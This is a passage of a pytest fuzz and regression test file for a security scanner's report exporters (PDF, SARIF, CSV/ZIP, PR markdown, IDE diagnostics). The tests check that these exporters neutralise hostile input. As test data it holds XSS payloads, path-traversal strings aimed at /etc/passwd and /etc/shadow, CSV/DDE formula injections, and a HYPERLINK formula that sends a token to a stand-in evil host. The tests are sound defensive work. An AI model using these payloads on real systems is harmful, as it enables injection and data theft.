        issues = [_rand_finding(rng, i) for i in range(4)]

        with patch.dict(
            sys.modules,
            {
                "weasyprint": fake_weasy,
                "weasyprint.text": fake_text,
                "weasyprint.text.fonts": fake_fonts,
                "weasyprint.urls": fake_urls,
            },
        ):
            # Regression #11: redact project, branch_name, task.id[:8], language, audit_domain
            pdf_task = ReportGenerator.generate_task_report(
                {
                    "id": DUMMY_TOKENS[0],
                    "branch_name": f"feat/{rng.choice(XSS_PAYLOADS)}/{DUMMY_TOKENS[1]}",
                    "quality_score": 82,
                    "scanned_files": 3,
                    "total_lines": 100,
                },
                issues,
                project=f"Proj {rng.choice(XSS_PAYLOADS)} {DUMMY_TOKENS[2]}",
                locale="en",
            )
            pdf_inst = ReportGenerator.generate_instant_report(
                {
                    "quality_score": 65,
                    "issues": issues,
                    "deterministic_findings": [],
                    "audit_domain": f"security-{DUMMY_TOKENS[3]}",
                },
                language=f"python {rng.choice(XSS_PAYLOADS)} {DUMMY_TOKENS[0]}",
                time=1.25,
                locale="en",
            )
        assert DUMMY_TOKENS[0][:8] not in captured[0]["string"]

        assert pdf_task.startswith(b"%PDF-") and pdf_inst.startswith(b"%PDF-")
        assert len(captured) == 2
        for idx, cap in enumerate(captured):
            aud = _audit_html(cap["string"])
            assert aud.script_count == 0
            assert aud.event_handlers == []
            assert aud.active_external_urls == []
            assert aud.dangerous_href_srcs == []
            _assert_no_leaked_tokens(cap["string"], f"standard report #{idx}")
            for bad_url in (
                "file:///etc/passwd",
                "https://evil.example/logo.png",
                "javascript:alert(1)",
                "data:image/svg+xml,<svg onload=alert(1)>",
            ):
                with pytest.raises(ValueError):
                    cap["url_fetcher"](bad_url)


# ---------------------------------------------------------------------------
# 3. sarif_export.py
# ---------------------------------------------------------------------------


class TestSarifExportFuzz:
    def test_sarif_schema_redaction_paths_and_strict_json_fuzz(self) -> None:
        rng = random.Random(SEED + 5)

        for kind in ("audit", "agent"):
            findings = [_rand_finding(rng, i) for i in range(20)]
            doc = export_task_sarif(
                {"id": f"task-{kind}-{_rand_token(rng)}"},
                findings,
                kind=kind,  # type: ignore[arg-type]
                tool_version=f"4.0.5-{rng.choice(XSS_PAYLOADS)[:12]}",
                suppressed_map={},
            )

            assert doc["$schema"] == "https://json.schemastore.org/sarif-2.1.0.json"
            assert doc["version"] == "2.1.0"
            assert len(doc["runs"]) == 1
            run = doc["runs"][0]
            rules = run["tool"]["driver"]["rules"]
            rule_ids = [r["id"] for r in rules]
            assert len(rule_ids) == len(set(rule_ids))
            rule_id_set = set(rule_ids)

            for res in run["results"]:
                assert res["ruleId"] in rule_id_set
                assert res["level"] in {"error", "warning", "note"}
                assert res["partialFingerprints"]["primaryLocationLineHash"]
                for loc in res.get("locations") or ():
                    phys = loc["physicalLocation"]
                    uri = phys["artifactLocation"]["uri"]
                    assert not uri.startswith("/")
                    assert ".." not in uri.split("/")
                    assert not re.match(r"^[A-Za-z]:", uri)
                    assert all(ord(ch) >= 32 and ord(ch) != 127 for ch in uri)
                    if "region" in phys:
                        reg = phys["region"]
                        assert reg["startLine"] >= 1
                        if "endLine" in reg:
                            assert reg["endLine"] >= reg["startLine"]

            dumped = _assert_strict_json(doc)
            _assert_no_leaked_tokens(dumped, f"sarif kind={kind}")

    def test_sarif_preserves_benign_oast_canary_while_redacting_secret_oast_token(self) -> None:
        doc = export_task_sarif(
            {"id": "t-oast"},
            [
                {
                    "id": "f-canary",
                    "title": "SSRF",
                    "severity": "critical",
                    "file_path": "app/http.py",
                    "verification_artifact": {
                        "oast_proof": {"verified": True, "token": DUMMY_OAST_CANARY}
                    },
                },
                {
                    "id": "f-secret-tok",
                    "title": "SSRF2",
                    "severity": "critical",
                    "file_path": "app/http.py",
                    "verification_artifact": {
                        "oast_proof": {"verified": True, "token": DUMMY_TOKENS[0]}
                    },
                },
            ],
            kind="agent",
        )
        assert (
            doc["runs"][0]["results"][0]["properties"]["oast_proof"]["token"] == DUMMY_OAST_CANARY
        )
        assert DUMMY_TOKENS[0] not in json.dumps(doc)

    def test_sarif_rejects_uri_schemes_and_sanitizes_non_finite_floats(self) -> None:
        # Regression #8
        for bad in PATH_ATTACKS_ENFORCED:
            assert _safe_sarif_rel_path(bad) == "", f"SARIF _safe_sarif_rel_path accepted {bad!r}"

        doc = export_task_sarif(
            {"id": "t-nan"},
            [
                {
                    "id": "f-nan",
                    "title": "ReDoS",
                    "severity": "high",
                    "file_path": "https://evil.example/payload.py",
                    "verification_artifact": {
                        "redos_proof": {
                            "verified": True,
                            "timing_curve": {
                                "growth_ratio": float("nan"),
                                "timings_ms": [float("inf"), float("-inf"), 1.0],
                            },
                        }
                    },
                }
            ],
            kind="agent",
        )
        res = doc["runs"][0]["results"][0]
        assert "locations" not in res
        assert res["properties"]["redos_proof"]["timing_curve"]["growth_ratio"] is None
        assert res["properties"]["redos_proof"]["timing_curve"]["timings_ms"] == [None, None, 1.0]
        _assert_strict_json(doc)


# ---------------------------------------------------------------------------
# 4. deliverable_bundle.py
# ---------------------------------------------------------------------------


class TestDeliverableBundleCsvAndZipFuzz:
    def test_csv_formula_injection_bom_and_structure_fuzz(self) -> None:
        rng = random.Random(SEED + 6)
        payload_rows: list[dict[str, Any]] = []
        # Regression #5: leading newline, space, and control-char prefixed formulas
        for tricky in ("\n=CMD()", " =CMD()", "  \t+1+1", "\x00=CMD()", "\x00 -2", "\r\n@SUM(A1)"):
            assert _neutralize_csv_cell(tricky) == f"'{tricky}"

        formula_cases = [f"{prefix}cmd|' /C calc'!A0" for prefix in ACTIVE_FORMULA_PREFIXES] + [
            " =CMD()",
            "\x00=CMD()",
            "\n=CMD()",
            f'=HYPERLINK("http://evil.invalid?t={DUMMY_TOKENS[0]}")',
            'quoted,"comma"\r\nnextline',
            f"nul\x00byte {DUMMY_TOKENS[1]}",
        ]
        for idx, cell in enumerate(formula_cases):
            payload_rows.append(
                {
                    "id": f"csv-{idx}",
                    "title": cell,
                    "severity": rng.choice(("critical", "high", "medium", "low")),
                    "file_path": cell,
                    "description": cell,
                    "remediation_guide": cell,
                    "status": cell,
                    "verification_tier": cell,
                    "line_start": 1,
                    "line_end": 2,
                }
            )

        for locale in ("zh", "en"):
            raw_csv = build_findings_csv(
                payload_rows,
                suppressed_findings=[
                    {
                        "title": f"=1+1 {DUMMY_TOKENS[2]}",
                        "severity": "low",
                        "file_path": "@evil",
                        "suppression_rule": {
                            "status": "+fp",
                            "reason": "\r=CMD()",
                            "expires_at": "-1",
                        },
                    }
                ],
                locale=locale,
            )
            assert raw_csv.startswith(b"\xef\xbb\xbf")
            text = raw_csv[3:].decode("utf-8")
            _assert_no_leaked_tokens(text, f"csv locale={locale}")

            rows = list(csv.reader(io.StringIO(text, newline="")))
            assert len(rows) == 1 + len(payload_rows) + 1
            col_count = len(rows[0])
            for r_idx, row in enumerate(rows[1:], start=1):
                assert len(row) == col_count, f"CSV row {r_idx} column mismatch"
                for c_idx, cell in enumerate(row):
                    if not cell:
                        continue
                    if r_idx == len(rows) - 1 and c_idx == 1 and cell == "-":
                        continue
                    assert cell[0] not in ACTIVE_FORMULA_PREFIXES, (
                        f"Unneutralized formula prefix in cell {cell!r}"
                    )

    def test_deliverable_zip_determinism_csp_redaction_and_validity(self) -> None:
        rng = random.Random(SEED + 7)
        findings = [_rand_finding(rng, i) for i in range(5)]
        suppressed = [
            {
                "title": f"Sup {rng.choice(XSS_PAYLOADS)} {DUMMY_TOKENS[0]}",
                "severity": "low",
                "file_path": "sup.py",
                "suppression_rule": {"status": "wont_fix", "reason": f"=1+1 {DUMMY_TOKENS[1]}"},
            }
        ]
        kwargs = {
            "task": {
                "id": f"zip-t1-{DUMMY_TOKENS[0]}",
                "generated_at": "2027-01-02T00:00:00+00:00",
                "security_score": 68.0,
            },
            "project_name": f"ZipProj {XSS_PAYLOADS[0]} {DUMMY_TOKENS[2]}",
            "active_findings": findings,
            "suppressed_findings": suppressed,
            "repo_stats": {
                "quality_hotspots": {
                    "hotspots": {"a.py": 60.0},
                    "metrics_summary": {f"hotspot-count-{DUMMY_TOKENS[2]}": DUMMY_TOKENS[3]},
                }
            },
            "audit_domain": "all",
            "locale": "en",
            "sbom_doc": {"bomFormat": "CycloneDX", "specVersion": "1.5", "components": []},
        }

        z1 = build_deliverable_zip(**kwargs)
        z2 = build_deliverable_zip(**kwargs)
        assert z1 == z2, "Deliverable ZIP must be byte-for-byte deterministic"

        with zipfile.ZipFile(io.BytesIO(z1), mode="r") as zf:
            assert zf.testzip() is None
            names = zf.namelist()
            for name in names:
                assert not name.startswith("/") and ".." not in name.split("/")
                data = zf.read(name).decode("utf-8")
                _assert_no_leaked_tokens(data, f"zip member {name}")

            assert "01_interactive_report.html" in names
            assert "03_executive_slides.html" in names
            assert "05_findings.sarif.json" in names
            assert "06_remediation_tracker.csv" in names
            assert "README.txt" in names

            for html_name in ("01_interactive_report.html", "03_executive_slides.html"):
                aud = _audit_html(zf.read(html_name).decode("utf-8"))
                assert aud.meta_csp == [EXPECTED_CSP], f"Missing CSP in {html_name}"
                assert aud.event_handlers == [], f"Event handler in {html_name}"
                assert aud.active_external_urls == [], f"External URL in {html_name}"
                assert aud.dangerous_href_srcs == [], f"Dangerous URI in {html_name}"
                assert not aud.unbalanced_script

            sarif = json.loads(
                zf.read("05_findings.sarif.json").decode("utf-8"),
                parse_constant=lambda c: (_ for _ in ()).throw(ValueError(c)),
            )
            assert sarif["version"] == "2.1.0"
            csv_bytes = zf.read("06_remediation_tracker.csv")
            assert csv_bytes.startswith(b"\xef\xbb\xbf")


# ---------------------------------------------------------------------------
# 5. pr_audit_renderer.py
# ---------------------------------------------------------------------------


class TestPrAuditRendererInjectionAndRedactionFuzz:
    def test_pr_markdown_annotations_and_gate_fuzz(self) -> None:
        rng = random.Random(SEED + 8)
        findings = [_rand_finding(rng, i) for i in range(15)]

        gate = evaluate_pr_gate(findings, fail_on="high", max_count=0)
        assert gate["verdict"] in {"PASS", "FAIL"}
        assert gate["evaluated_count"] + gate["suppressed_count"] == len(findings)

        annotations = build_pr_annotations(findings, max_annotations=10)
        assert len(annotations) <= 10
        for ann in annotations:
            assert ann["annotation_level"] in {"failure", "warning", "notice"}
            assert ann["start_line"] >= 1
            assert ann["end_line"] >= ann["start_line"]
            assert len(ann["title"]) <= 255
            assert len(ann["message"]) <= 4000
            assert not ann["path"].startswith("/")
            assert ".." not in ann["path"].split("/")
            assert all(ord(ch) >= 32 and ord(ch) != 127 for ch in ann["path"])
            _assert_no_leaked_tokens(ann["title"], "pr annotation title")
            _assert_no_leaked_tokens(ann["message"], "pr annotation message")

        md = render_pr_markdown(
            findings,
            base_ref=f"main`{XSS_PAYLOADS[0]}-{DUMMY_TOKENS[0]}",
            head_ref=f"feat\n<svg onload=alert(1)>-{DUMMY_TOKENS[1]}",
            changed_files=5,
            fail_on="high",
            max_count=0,
        )
        _assert_no_leaked_tokens(md, "pr_audit_renderer markdown")

        # Fenced diffs/PoCs must stay balanced even when carrying arbitrary XSS/backtick payloads.
        outside_fences, _ = _strip_fenced_code_blocks(md)
        aud = _audit_html(outside_fences)
        assert aud.event_handlers == [], f"Raw event handler in PR markdown: {aud.event_handlers}"
        assert aud.script_count == 0, (
            "Raw <script> tag injected into PR markdown outside code fence"
        )
        assert aud.dangerous_href_srcs == [], "Raw dangerous href/src in PR markdown"

        in_table = False
        for line in outside_fences.splitlines():
            if line.startswith("| Severity | Rule | Location | Title | Proofs | Patch |"):
                in_table = True
                continue
            if in_table:
                if not line.startswith("|"):
                    in_table = False
                    continue
                unescaped_pipes = re.findall(r"(?<!\\)\|", line)
                assert len(unescaped_pipes) == 7, f"Broken PR table row columns: {line!r}"

    def test_pr_markdown_escapes_refs_badges_excerpt_and_drops_unsafe_paths(self) -> None:
        # Regression #6 & #7 (exact repros from board #1294)
        md = render_pr_markdown(
            [
                {
                    "id": "f1",
                    "title": "<img src=x onerror=alert(1)>",
                    "severity": "high",
                    "file_path": "/etc/passwd\x00.py",
                    "finding_metadata": {
                        "patch_verification": {
                            "patch_status": "patch_failed` <script>alert(1)</script>",
                            "summary_excerpt": "<img src=x onerror=alert(1)>",
                        },
                        "oast_proof": {
                            "verified": True,
                            "protocols_observed": ["http`<script>alert(1)</script>"],
                            "hit_count": 1,
                        },
                    },
                }
            ],
            base_ref="main`<script>alert(1)</script>",
            head_ref="feat\n<svg onload=alert(1)>",
        )
        assert "etc/passwd" not in md
        outside_fences, _ = _strip_fenced_code_blocks(md)
        aud = _audit_html(outside_fences)
        assert aud.script_count == 0
        assert aud.event_handlers == []
        assert aud.dangerous_href_srcs == []
        assert "<script>" not in outside_fences
        assert "<img " not in outside_fences
        assert "<svg " not in outside_fences


# ---------------------------------------------------------------------------
# 6. ide_diagnostics_exporter.py
# ---------------------------------------------------------------------------


class TestIdeDiagnosticsExporterFuzz:
    def test_lsp_and_vscode_matcher_fuzz(self) -> None:
        rng = random.Random(SEED + 9)
        findings = [_rand_finding(rng, i, finite_proof_floats=True) for i in range(25)]
        for bad_hdr in (
            "+++ /etc/cron.d/pwn",
            "+++ b//etc/passwd",
            "+++ a/../../etc/shadow",
            "+++ C:/Windows/win.ini",
        ):
            findings.append(
                {
                    "id": f"bad-patch-{bad_hdr}",
                    "title": f"Bad patch {XSS_PAYLOADS[0]}",
                    "severity": "high",
                    "file_path": "app/safe.py",
                    "line_start": 1,
                    "finding_metadata": {
                        "patch_verification": {
                            "patch_status": "patch_verified",
                            "applied_diff": (
                                f"--- a/app/safe.py\n{bad_hdr}\n@@ -1,1 +1,1 @@\n-a\n+b\n"
                            ),
                        }
                    },
                }
            )

        lsp = export_ide_diagnostics(findings, format="lsp", task_id=f"t-{DUMMY_TOKENS[0]}")
        assert lsp["schema"] == LSP_SCHEMA
        assert lsp["total_findings"] == len(lsp["diagnostics"])
        lsp_json = _assert_strict_json(lsp)
        _assert_no_leaked_tokens(lsp_json, "ide lsp export")

        rebuilt_by_uri: dict[str, list[dict[str, Any]]] = {}
        for diag in lsp["diagnostics"]:
            uri = diag["uri"]
            assert uri.startswith("file:///")
            assert ".." not in uri.split("/")
            assert all(ord(ch) >= 32 and ord(ch) != 127 for ch in uri)
            assert diag["severity"] in {1, 2, 3, 4}
            rng_obj = diag["range"]
            assert rng_obj["start"]["line"] >= 0 and rng_obj["start"]["character"] >= 0
            assert (rng_obj["end"]["line"], rng_obj["end"]["character"]) >= (
                rng_obj["start"]["line"],
                rng_obj["start"]["character"],
            )
            rebuilt_by_uri.setdefault(uri, []).append({k: v for k, v in diag.items() if k != "uri"})
        assert rebuilt_by_uri == lsp["diagnostics_by_uri"]

        for action in lsp["code_actions"]:
            for edit_uri, edits in action["edit"]["changes"].items():
                assert edit_uri.startswith("file:///")
                assert (
                    "/etc/" not in edit_uri and ".." not in edit_uri and "Windows" not in edit_uri
                )
                for ed in edits:
                    assert ed["range"]["start"]["line"] >= 0
                    assert ed["range"]["end"]["line"] >= ed["range"]["start"]["line"]

        vscode = export_ide_diagnostics(
            findings, format="vscode_matcher", task_id=f"t-{DUMMY_TOKENS[1]}"
        )
        assert vscode["schema"] == VSCODE_MATCHER_SCHEMA
        vscode_json = _assert_strict_json(vscode)
        _assert_no_leaked_tokens(vscode_json, "ide vscode_matcher export")

        matcher_re = re.compile(vscode["problem_matcher"]["pattern"]["regexp"])
        for entry in vscode["entries"]:
            assert not entry["file"].startswith("/")
            assert ".." not in entry["file"].split("/")
            formatted = (
                f"{entry['file']}:{entry['line']}:{entry['col']}: "
                f"{entry['severity']} [{entry['code']}] {entry['message']}"
            )
            m = matcher_re.match(formatted)
            assert m is not None, f"VS Code problem matcher failed on line: {formatted!r}"
            assert m.group(5) == entry["code"], (
                f"VS Code problem matcher code truncated: {m.group(5)!r} != {entry['code']!r}"
            )

    def test_ide_safe_rel_path_rejects_traversal_abs_windows_and_control_chars(self) -> None:
        # Regression #9
        for bad in PATH_ATTACKS_ENFORCED:
            assert _safe_rel_path(bad) == "", f"IDE _safe_rel_path accepted {bad!r}"

    def test_ide_vscode_matcher_sanitizes_shadowlens_rule_id(self) -> None:
        # Regression #10
        vscode = export_ide_diagnostics(
            [
                {
                    "id": "f-rule-1",
                    "title": "Rule test",
                    "severity": "high",
                    "file_path": "app/main.py",
                    "line_start": 1,
                    "rule_id": "shadowlens/a]b",
                },
                {
                    "id": "f-rule-2",
                    "title": "Rule html",
                    "severity": "medium",
                    "file_path": "app/main.py",
                    "line_start": 2,
                    "rule_id": "shadowlens/<script>\r\nalert(1)]",
                },
            ],
            format="vscode_matcher",
        )
        matcher_re = re.compile(vscode["problem_matcher"]["pattern"]["regexp"])
        for entry in vscode["entries"]:
            assert "]" not in entry["code"]
            assert "\n" not in entry["code"] and "\r" not in entry["code"]
            assert "<" not in entry["code"] and ">" not in entry["code"]
            formatted = (
                f"{entry['file']}:{entry['line']}:{entry['col']}: "
                f"{entry['severity']} [{entry['code']}] {entry['message']}"
            )
            m = matcher_re.match(formatted)
            assert m is not None, f"VS Code problem matcher failed on line: {formatted!r}"
            assert m.group(5) == entry["code"]
